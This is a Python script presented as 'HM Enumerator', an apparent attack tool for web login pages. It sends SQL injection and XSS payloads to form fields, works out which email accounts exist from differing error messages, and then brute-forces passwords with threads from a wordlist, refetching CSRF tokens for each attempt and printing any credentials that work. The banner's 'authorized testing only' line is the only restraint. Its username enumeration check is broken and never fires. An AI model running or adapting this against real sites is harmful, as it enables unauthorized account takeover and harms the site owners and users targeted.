#!/usr/bin/env python3

import requests
import sys
import re
from time import sleep
from concurrent.futures import ThreadPoolExecutor, as_completed
from bs4 import BeautifulSoup
from urllib.parse import urlparse, urljoin

# Color codes for Kali Linux terminal
class Colors:
    HEADER = '\033[95m'
    OKBLUE = '\033[94m'
    OKGREEN = '\033[92m'
    WARNING = '\033[93m'
    FAIL = '\033[91m'
    ENDC = '\033[0m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'
    PURPLE = '\033[0;35m'
    CYAN = '\033[0;36m'
    RED = '\033[0;31m'
    GREEN = '\033[0;32m'
    YELLOW = '\033[1;33m'
    BLUE = '\033[0;34m'

# ASCII Art with colors
BANNER = f"""
{Colors.RED}██╗░░██╗███╗░░░███╗███████╗███╗░░██╗
{Colors.RED}██║░░██║████╗░████║██╔════╝████╗░██║
{Colors.YELLOW}███████║██╔████╔██║█████╗░░██╔██╗██║
{Colors.YELLOW}██╔══██║██║╚██╔╝██║██╔══╝░░██║╚████║
{Colors.GREEN}██║░░██║██║░╚═╝░██║███████╗██║░╚███║
{Colors.GREEN}╚═╝░░╚═╝╚═╝░░░░░╚═╝  ╚══════╝╚═╝░░╚══╝
"""

class HMEnumerator:
    def __init__(self, target_url, max_threads=10):
        self.session = requests.Session()
        self.headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
            'Content-Type': 'application/x-www-form-urlencoded',
        }
        self.target_url = target_url
        self.base_url = self.get_base_url(target_url)
        self.max_threads = max_threads
        self.delay = 0
        self.csrf_token_name = None
        self.csrf_token_value = None
        self.vulnerabilities = {
            'SQLi': False,
            'XSS': False,
            'Username_Enumeration': False,
            'Email_Enumeration': False
        }

    def get_base_url(self, url):
        """Extract base URL from the target URL"""
        parsed = urlparse(url)
        return f"{parsed.scheme}://{parsed.netloc}"

    def print_status(self, message, status="info"):
        """Print colored status messages"""
        if status == "info":
            print(f"{Colors.BLUE}[*]{Colors.ENDC} {message}")
        elif status == "success":
            print(f"{Colors.GREEN}[+]{Colors.ENDC} {message}")
        elif status == "warning":
            print(f"{Colors.YELLOW}[!]{Colors.ENDC} {message}")
        elif status == "error":
            print(f"{Colors.RED}[-]{Colors.ENDC} {message}")
        elif status == "important":
            print(f"{Colors.PURPLE}[!]{Colors.ENDC} {Colors.BOLD}{message}{Colors.ENDC}")

    def scan_vulnerabilities(self):
        """Scan the target for common vulnerabilities"""
        self.print_status("Starting vulnerability scan...", "info")
        
        # Check for SQL Injection
        self.test_sqli()
        
        # Check for XSS
        self.test_xss()
        
        # Check for Username/Email Enumeration
        self.test_enumeration()
        
        # Print scan results
        self.print_vulnerability_report()

    def test_sqli(self):
        """Test for SQL Injection vulnerabilities"""
        test_payloads = [
            "'",
            "\"",
            "' OR '1'='1",
            "\" OR \"1\"=\"1",
            "' OR 1=1--",
            "admin'--",
            "1' ORDER BY 1--",
            "1' UNION SELECT null,table_name FROM information_schema.tables--"
        ]
        
        try:
            # First check if CSRF token is needed
            self.get_csrf_token()
            
            # Get form action URL
            response = self.session.get(self.target_url, headers=self.headers, timeout=5)
            soup = BeautifulSoup(response.text, 'html.parser')
            form = soup.find('form')
            
            if not form:
                self.print_status("No form found for SQLi testing", "warning")
                return
                
            form_action = form.get('action', self.target_url)
            if not form_action.startswith('http'):
                form_action = urljoin(self.base_url, form_action)
                
            # Find input fields
            inputs = form.find_all('input')
            data = {}
            for input_tag in inputs:
                name = input_tag.get('name')
                if name and name.lower() not in ['submit', 'csrf_token', '_token']:
                    data[name] = "test"
            
            if not data:
                self.print_status("No suitable input fields found for SQLi testing", "warning")
                return
            
            # Test each payload
            for payload in test_payloads:
                test_data = data.copy()
                for field in test_data:
                    test_data[field] = payload
                
                # Add CSRF token if available
                if self.csrf_token_name and self.csrf_token_value:
                    test_data[self.csrf_token_name] = self.csrf_token_value
                
                try:
                    response = self.session.post(
                        form_action,
                        headers=self.headers,
                        data=test_data,
                        timeout=5
                    )
                    
                    # Check for common SQL error messages
                    errors = [
                        "SQL syntax",
                        "MySQL server",
                        "ORA-00933",
                        "syntax error",
                        "unclosed quotation mark",
                        "SQL command not properly ended"
                    ]
                    
                    if any(error.lower() in response.text.lower() for error in errors):
                        self.vulnerabilities['SQLi'] = True
                        self.print_status(f"Potential SQL Injection vulnerability found with payload: {payload}", "success")
                        return
                        
                except Exception as e:
                    continue
                    
        except Exception as e:
            self.print_status(f"Error during SQLi testing: {str(e)}", "error")

    def test_xss(self):
        """Test for XSS vulnerabilities"""
        test_payloads = [
            "<script>alert('XSS')</script>",
            "\"><script>alert('XSS')</script>",
            "'><script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg/onload=alert('XSS')>"
        ]
        
        try:
            # First check if CSRF token is needed
            self.get_csrf_token()
            
            # Get form action URL
            response = self.session.get(self.target_url, headers=self.headers, timeout=5)
            soup = BeautifulSoup(response.text, 'html.parser')
            form = soup.find('form')
            
            if not form:
                self.print_status("No form found for XSS testing", "warning")
                return
                
            form_action = form.get('action', self.target_url)
            if not form_action.startswith('http'):
                form_action = urljoin(self.base_url, form_action)
                
            # Find input fields
            inputs = form.find_all('input')
            data = {}
            for input_tag in inputs:
                name = input_tag.get('name')
                if name and name.lower() not in ['submit', 'csrf_token', '_token']:
                    data[name] = "test"
            
            if not data:
                self.print_status("No suitable input fields found for XSS testing", "warning")
                return
            
            # Test each payload
            for payload in test_payloads:
                test_data = data.copy()
                for field in test_data:
                    test_data[field] = payload
                
                # Add CSRF token if available
                if self.csrf_token_name and self.csrf_token_value:
                    test_data[self.csrf_token_name] = self.csrf_token_value
                
                try:
                    response = self.session.post(
                        form_action,
                        headers=self.headers,
                        data=test_data,
                        timeout=5
                    )
                    
                    # Check if payload is reflected in response
                    if payload in response.text:
                        self.vulnerabilities['XSS'] = True
                        self.print_status(f"Potential XSS vulnerability found with payload: {payload}", "success")
                        return
                        
                except Exception as e:
                    continue
                    
        except Exception as e:
            self.print_status(f"Error during XSS testing: {str(e)}", "error")

    def test_enumeration(self):
        """Test for username/email enumeration vulnerabilities"""
        test_users = [
            "admin",
            "administrator",
            "test",
            "user",
            "demo"
        ]
        
        test_emails = [
            "admin@example.com",
            "test@example.com",
            "user@example.com",
            "nonexistent@example123456.com"
        ]
        
        try:
            # First check if CSRF token is needed
            self.get_csrf_token()
            
            # Get form action URL
            response = self.session.get(self.target_url, headers=self.headers, timeout=5)
            soup = BeautifulSoup(response.text, 'html.parser')
            form = soup.find('form')
            
            if not form:
                self.print_status("No form found for enumeration testing", "warning")
                return
                
            form_action = form.get('action', self.target_url)
            if not form_action.startswith('http'):
                form_action = urljoin(self.base_url, form_action)
                
            # Find input fields
            inputs = form.find_all('input')
            username_field = None
            email_field = None
            
            for input_tag in inputs:
                name = input_tag.get('name', '').lower()
                if 'user' in name or 'name' in name:
                    username_field = name
                elif 'email' in name or 'mail' in name:
                    email_field = name
            
            # Test username enumeration
            if username_field:
                valid_responses = []
                invalid_responses = []
                
                for user in test_users:
                    data = {}
                    data[username_field] = user
                    # Add dummy password
                    for input_tag in inputs:
                        name = input_tag.get('name')
                        if name and 'pass' in name.lower():
                            data[name] = "invalid_password"
                    
                    # Add CSRF token if available
                    if self.csrf_token_name and self.csrf_token_value:
                        data[self.csrf_token_name] = self.csrf_token_value
                    
                    try:
                        response = self.session.post(
                            form_action,
                            headers=self.headers,
                            data=data,
                            timeout=5
                        )
                        
                        if "invalid" in user:  # This should be invalid
                            invalid_responses.append(response.text)
                        else:
                            valid_responses.append(response.text)
                            
                    except Exception as e:
                        continue
                
                # Compare responses for differences
                if valid_responses and invalid_responses:
                    sample_valid = valid_responses[0]
                    sample_invalid = invalid_responses[0]
                    
                    if sample_valid != sample_invalid:
                        self.vulnerabilities['Username_Enumeration'] = True
                        self.print_status("Potential Username Enumeration vulnerability found", "success")
            
            # Test email enumeration
            if email_field:
                valid_responses = []
                invalid_responses = []
                
                for email in test_emails:
                    data = {}
                    data[email_field] = email
                    # Add dummy password
                    for input_tag in inputs:
                        name = input_tag.get('name')
                        if name and 'pass' in name.lower():
                            data[name] = "invalid_password"
                    
                    # Add CSRF token if available
                    if self.csrf_token_name and self.csrf_token_value:
                        data[self.csrf_token_name] = self.csrf_token_value
                    
                    try:
                        response = self.session.post(
                            form_action,
                            headers=self.headers,
                            data=data,
                            timeout=5
                        )
                        
                        if "nonexistent" in email:  # This should be invalid
                            invalid_responses.append(response.text)
                        else:
                            valid_responses.append(response.text)
                            
                    except Exception as e:
                        continue
                
                # Compare responses for differences
                if valid_responses and invalid_responses:
                    sample_valid = valid_responses[0]
                    sample_invalid = invalid_responses[0]
                    
                    if sample_valid != sample_invalid:
                        self.vulnerabilities['Email_Enumeration'] = True
                        self.print_status("Potential Email Enumeration vulnerability found", "success")
                        
        except Exception as e:
            self.print_status(f"Error during enumeration testing: {str(e)}", "error")

    def print_vulnerability_report(self):
        """Print a summary of found vulnerabilities"""
        self.print_status("Vulnerability Scan Results:", "info")
        print(f"\n{Colors.BOLD}{'Vulnerability':<25}{'Status':<15}{Colors.ENDC}")
        print("-" * 40)
        
        for vuln, status in self.vulnerabilities.items():
            if status:
                status_str = f"{Colors.RED}Vulnerable{Colors.ENDC}"
            else:
                status_str = f"{Colors.GREEN}Not Vulnerable{Colors.ENDC}"
            print(f"{vuln:<25}{status_str:<15}")
        
        print("\n")

    def get_csrf_token(self):
        """Extract CSRF token from the login form."""
        try:
            response = self.session.get(self.target_url, headers=self.headers, timeout=5)
            soup = BeautifulSoup(response.text, 'html.parser')
            
            # Look for common CSRF token patterns
            csrf_input = soup.find('input', {'name': 'csrf_token'}) or \
                         soup.find('input', {'name': '_token'}) or \
                         soup.find('input', {'name': 'authenticity_token'}) or \
                         soup.find('input', {'name': 'csrfmiddlewaretoken'}) or \
                         soup.find('input', {'name': 'token'})
            
            if csrf_input:
                self.csrf_token_name = csrf_input.get('name')
                self.csrf_token_value = csrf_input.get('value')
                return True
            return False
        except Exception as e:
            self.print_status(f"Error getting CSRF token: {str(e)}", "error")
            return False

    def check_email(self, email, test_password="password123"):
        """Check if an email exists in the system."""
        # Get fresh CSRF token for each attempt
        if not self.get_csrf_token():
            self.print_status("CSRF token not found, proceeding without it", "warning")
        
        data = {
            'useremail': email,
            'userpassword': test_password,
        }
        
        # Add CSRF token if available
        if self.csrf_token_name and self.csrf_token_value:
            data[self.csrf_token_name] = self.csrf_token_value

        try:
            response = self.session.post(
                self.target_url,
                headers=self.headers,
                data=data,
                allow_redirects=False,
                timeout=5
            )
            
            if "We cant found any acount for this email" in response.text:
                return {'status': 'invalid', 'message': 'Email does not exist'}
            elif response.status_code == 302:
                return {'status': 'valid', 'message': 'Email exists (valid credentials)'}
            elif "Wrong credentials" in response.text:
                return {'status': 'valid', 'message': 'Email exists (invalid password)'}
            return {'status': 'unknown', 'message': 'Unknown response'}
            
        except Exception as e:
            return {'status': 'error', 'message': str(e)}

    def check_password(self, email, password):
        """Check if a password is valid for a given email."""
        # Get fresh CSRF token for each attempt
        if not self.get_csrf_token():
            self.print_status("CSRF token not found, proceeding without it", "warning")
        
        data = {
            'useremail': email,
            'userpassword': password,
        }
        
        # Add CSRF token if available
        if self.csrf_token_name and self.csrf_token_value:
            data[self.csrf_token_name] = self.csrf_token_value

        try:
            response = self.session.post(
                self.target_url,
                headers=self.headers,
                data=data,
                allow_redirects=False,
                timeout=5
            )
            
            if response.status_code == 302:
                return {'status': 'valid', 'message': 'Valid credentials', 'email': email, 'password': password}
            elif "Wrong credentials" in response.text:
                return {'status': 'invalid', 'message': 'Invalid password'}
            return {'status': 'unknown', 'message': 'Unknown response'}
            
        except Exception as e:
            return {'status': 'error', 'message': str(e)}

    def enumerate_credentials(self, email_file, password_file):
        """Main function that handles both email and password enumeration."""
        self.print_status("Starting vulnerability scan...", "info")
        self.scan_vulnerabilities()
        
        self.print_status("Starting email enumeration phase...", "info")
        valid_emails = []
        
        try:
            with open(email_file, 'r') as f:
                emails = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            self.print_status(f"Email file '{email_file}' not found", "error")
            return

        # First check if CSRF token is needed
        self.print_status("Checking for CSRF token requirements...", "info")
        if self.get_csrf_token():
            self.print_status(f"Found CSRF token: {self.csrf_token_name}", "success")
        else:
            self.print_status("No CSRF token found, proceeding without it", "warning")

        for email in emails:
            result = self.check_email(email)
            if result['status'] == 'valid':
                self.print_status(f"Valid email found: {email} - {result['message']}", "success")
                valid_emails.append(email)
            else:
                self.print_status(f"Invalid email: {email} - {result['message']}", "error")
        
        if not valid_emails:
            self.print_status("No valid emails found. Exiting.", "warning")
            return
        
        self.print_status(f"Found {len(valid_emails)} valid email(s):", "success")
        for email in valid_emails:
            print(f"  {Colors.CYAN}-{Colors.ENDC} {email}")
        
        proceed = input(f"\n{Colors.YELLOW}[?]{Colors.ENDC} Proceed with password brute-forcing? (Y/n): ").strip().lower()
        if proceed not in ('', 'y', 'yes'):
            self.print_status("Operation cancelled by user.", "warning")
            return
        
        self.print_status("Starting password brute-forcing phase...", "info")
        try:
            with open(password_file, 'r') as f:
                passwords = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            self.print_status(f"Password file '{password_file}' not found", "error")
            return
        
        credentials_found = []
        
        for email in valid_emails:
            self.print_status(f"Testing passwords for: {Colors.CYAN}{email}{Colors.ENDC}", "info")
            
            # Use threading for parallel password attempts
            with ThreadPoolExecutor(max_workers=self.max_threads) as executor:
                futures = [executor.submit(self.check_password, email, password) for password in passwords]
                
                for future in as_completed(futures):
                    result = future.result()
                    if result['status'] == 'valid':
                        self.print_status(f"CREDENTIALS FOUND: {Colors.GREEN}{result['email']}:{result['password']}{Colors.ENDC}", "important")
                        credentials_found.append((result['email'], result['password']))
                        # Cancel remaining futures for this email
                        for f in futures:
                            f.cancel()
                        break
                    elif result['status'] == 'invalid':
                        print(f"{Colors.RED}[-]{Colors.ENDC} Testing: {email}:{result.get('password', '').ljust(20)}", end='\r')
        
        self.print_results(credentials_found)

    def print_results(self, credentials):
        """Print final results summary."""
        if credentials:
            self.print_status("Successful logins found:", "success")
            for email, password in credentials:
                print(f"  {Colors.GREEN}-{Colors.ENDC} {email}:{Colors.GREEN}{password}{Colors.ENDC}")
        else:
            self.print_status("No valid credentials found", "error")
def main():
    print(BANNER)
    print(f"{Colors.CYAN}[*]{Colors.PURPLE} HM Enumerator v1.0{Colors.ENDC} | {Colors.YELLOW}For authorized security testing only{Colors.ENDC}\n")
    print(f"{Colors.CYAN}[*]{Colors.ENDC} Generated By: {Colors.BLUE}Hisham Al-Hamdi{Colors.ENDC} | {Colors.BLUE}2025{Colors.ENDC} \n")
    
    if len(sys.argv) != 3:
        print(f"{Colors.RED}Usage:{Colors.ENDC} python3 hmenumerator.py <email_list> <password_list>")
        print(f"{Colors.RED}Example:{Colors.ENDC} python3 hmenumerator.py emails.txt passwords.txt")
        sys.exit(1)
    
    target_url = input(f"{Colors.YELLOW}[?]{Colors.ENDC} Enter target URL (e.g., http://example.com/login.php): ").strip()
    if not target_url:
        print(f"{Colors.RED}[!]{Colors.ENDC} Error: Target URL cannot be empty")
        sys.exit(1)
    
    try:
        threads = int(input(f"{Colors.YELLOW}[?]{Colors.ENDC} Enter number of threads (default 10): ") or 10)
    except ValueError:
        threads = 10
    
    enumerator = HMEnumerator(target_url, max_threads=threads)
    enumerator.enumerate_credentials(sys.argv[1], sys.argv[2])

if __name__ == "__main__":
    main()
